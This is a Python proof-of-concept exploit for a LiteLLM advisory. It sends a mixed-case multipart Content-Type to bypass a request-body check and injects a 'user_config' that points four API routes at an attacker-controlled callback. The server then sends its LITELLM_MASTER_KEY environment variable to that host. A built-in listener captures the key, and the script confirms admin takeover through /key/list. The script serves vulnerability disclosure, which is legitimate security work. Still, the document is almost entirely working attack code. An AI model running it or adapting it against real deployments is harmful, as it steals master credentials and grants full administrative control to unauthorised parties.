#!/usr/bin/env python3
"""
PoC for GHSA-6g5v-v6mm-qqfv — LiteLLM: any virtual key -> master key (admin).

A mixed-case form Content-Type (e.g. "Multipart/Form-data; boundary=x") makes
LiteLLM's auth-time body check read an empty body while the route handler
re-reads the raw body as JSON. Banned request-body fields such as `user_config`
therefore reach the handler unchecked.

With `user_config` a caller can point a temporary deployment at an attacker URL
and set `api_key: "os.environ/LITELLM_MASTER_KEY"`. LiteLLM resolves the
`os.environ/` prefix and sends the master key in the Authorization header to the
attacker. The leaked key is then verified as admin via /key/list.

Tested routes (LiteLLM v1.112.3):
  POST /v1/rerank
  POST /v1/moderations
  POST /v1/audio/speech
  POST /v1/images/generations

Usage:
  # simplest: built-in listener, auto-detected callback IP
  python3 poc_all4.py --target http://127.0.0.1:4000 --key sk-...

  # or pair with listener.py on another machine
  python3 listener.py 8080
  python3 poc_all4.py --target http://<host>:4000 --key sk-... \
      --callback http://<attacker-ip>:8080/v1
"""
import argparse
import http.server
import json
import socket
import threading
import urllib.error
import urllib.parse
import urllib.request

CAPTURED = []
LOCK = threading.Lock()


class Handler(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get("content-length") or 0)
        body = self.rfile.read(n) if n else b""
        with LOCK:
            CAPTURED.append((self.path, dict(self.headers), body))
        out = b'{"id":"poc","results":[{"index":0,"relevance_score":0.9}],"usage":{"total_tokens":1}}'
        self.send_response(200)
        self.send_header("content-type", "application/json")
        self.send_header("content-length", str(len(out)))
        self.end_headers()
        self.wfile.write(out)

    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"{}")

    def log_message(self, *args):
        pass


def post(url, key, content_type, body: bytes, timeout=25):
    req = urllib.request.Request(
        url,
        data=body,
        method="POST",
        headers={"Authorization": f"Bearer {key}", "Content-Type": content_type},
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return -1, str(e).encode()


def user_config(model, callback, env):
    return {
        "model_list": [{
            "model_name": "poc-model",
            "litellm_params": {
                "model": model,
                "api_base": callback,
                "api_key": f"os.environ/{env}",
            },
        }],
        "num_retries": 0,
    }


def cases(callback, env):
    return [
        ("/v1/rerank", "cohere/rerank-v3.5",
         {"model": "poc-model", "query": "x", "documents": ["a"],
          "user_config": user_config("cohere/rerank-v3.5", callback, env)}),
        ("/v1/moderations", "openai/omni-moderation-latest",
         {"model": "poc-model", "input": "hi",
          "user_config": user_config("openai/omni-moderation-latest", callback, env)}),
        ("/v1/audio/speech", "openai/tts-1",
         {"model": "poc-model", "input": "hi", "voice": "alloy",
          "user_config": user_config("openai/tts-1", callback, env)}),
        ("/v1/images/generations", "openai/dall-e-3",
         {"model": "poc-model", "prompt": "cat",
          "user_config": user_config("openai/dall-e-3", callback, env)}),
    ]


def local_ip_for(target: str) -> str:
    """Best-effort source IP this machine uses to reach target."""
    host = urllib.parse.urlparse(target).hostname or "127.0.0.1"
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((host, 80))
        return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"
    finally:
        s.close()


def is_local_host(host: str, target: str) -> bool:
    if host in ("localhost", "127.0.0.1", "::1"):
        return True
    return host == local_ip_for(target)


def main():
    ap = argparse.ArgumentParser(description="LiteLLM GHSA-6g5v-v6mm-qqfv PoC (4 routes)")
    ap.add_argument("--target", required=True, help="LiteLLM base URL, e.g. http://127.0.0.1:4000")
    ap.add_argument("--key", required=True, help="any valid LiteLLM virtual key")
    ap.add_argument("--callback", default=None,
                    help="attacker URL reachable from LiteLLM, e.g. http://<ip>:8080/v1 "
                         "(default: built-in listener on --listen-port)")
    ap.add_argument("--env", default="LITELLM_MASTER_KEY",
                    help="environment variable to exfiltrate (default: LITELLM_MASTER_KEY)")
    ap.add_argument("--listen-port", type=int, default=8080,
                    help="port for the built-in listener (default: 8080)")
    ap.add_argument("--show-key", action="store_true", help="print the leaked key in full")
    args = ap.parse_args()

    target = args.target.rstrip("/")
    srv = None
    observe = False

    if args.callback is None:
        ip = local_ip_for(target)
        callback = f"http://{ip}:{args.listen_port}/v1"
        observe = True
        srv = http.server.ThreadingHTTPServer(("0.0.0.0", args.listen_port), Handler)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        print(f"[*] built-in listener on 0.0.0.0:{args.listen_port}, callback={callback}")
    else:
        callback = args.callback
        u = urllib.parse.urlparse(callback)
        port = u.port or (443 if u.scheme == "https" else 80)
        if u.hostname and is_local_host(u.hostname, target) and port == args.listen_port:
            observe = True
            srv = http.server.ThreadingHTTPServer(("0.0.0.0", args.listen_port), Handler)
            threading.Thread(target=srv.serve_forever, daemon=True).start()
            print(f"[*] built-in listener on 0.0.0.0:{args.listen_port}, callback={callback}")
        else:
            print(f"[*] external callback {callback}: results are printed by the listener, "
                  f"not by this script")

    mixed = "Multipart/Form-data; boundary=x"
    leaked = None
    results = []

    for path, model, payload in cases(callback, args.env):
        raw = json.dumps(payload).encode()

        ctl_st, ctl_body = post(f"{target}{path}", args.key, "application/json", raw)
        ctl_txt = ctl_body.decode(errors="replace").replace("\n", " ")
        ctl_blocked = ctl_st == 401 and "not allowed" in ctl_txt

        with LOCK:
            CAPTURED.clear()
        byp_st, _ = post(f"{target}{path}", args.key, mixed, raw)
        with LOCK:
            got = list(CAPTURED)

        token = ""
        if got:
            hdrs = got[0][1]
            auth = hdrs.get("authorization") or hdrs.get("Authorization") or ""
            token = auth.split(" ", 1)[1] if " " in auth else ""
            leaked = leaked or token

        if not observe:
            status = "BYPASS" if byp_st != 401 else "blocked"
            shown = ""
        elif token:
            status = "LEAK"
            shown = token if args.show_key else f"{token[:4]}…[redacted,len={len(token)}]"
        else:
            status = "bypass-no-leak" if byp_st != 401 else "blocked"
            shown = ""

        print(f"{path:26} ctrl={ctl_st}{' (blocked)' if ctl_blocked else ''}  "
              f"bypass={byp_st}  captured={len(got)}  {status:14} {shown}")
        results.append((path, status))

    print()
    if observe:
        n_leak = sum(1 for _, s in results if s == "LEAK")
        print(f"summary: {n_leak}/{len(results)} routes leaked {args.env} to the callback")
    else:
        n_bypass = sum(1 for _, s in results if s == "BYPASS")
        print(f"summary: {n_bypass}/{len(results)} routes bypassed the body check "
              f"(check the external listener for leaked headers)")

    if leaked:
        req = urllib.request.Request(
            f"{target}/key/list?page=1&size=1",
            headers={"Authorization": f"Bearer {leaked}"},
        )
        try:
            with urllib.request.urlopen(req, timeout=20) as r:
                d = json.loads(r.read())
                print(f"admin check: /key/list -> HTTP {r.status}, "
                      f"total keys={d.get('total_count')} => ADMIN TAKEOVER")
        except urllib.error.HTTPError as e:
            print(f"admin check: /key/list -> HTTP {e.code}")

    if srv is not None:
        srv.shutdown()


if __name__ == "__main__":
    main()
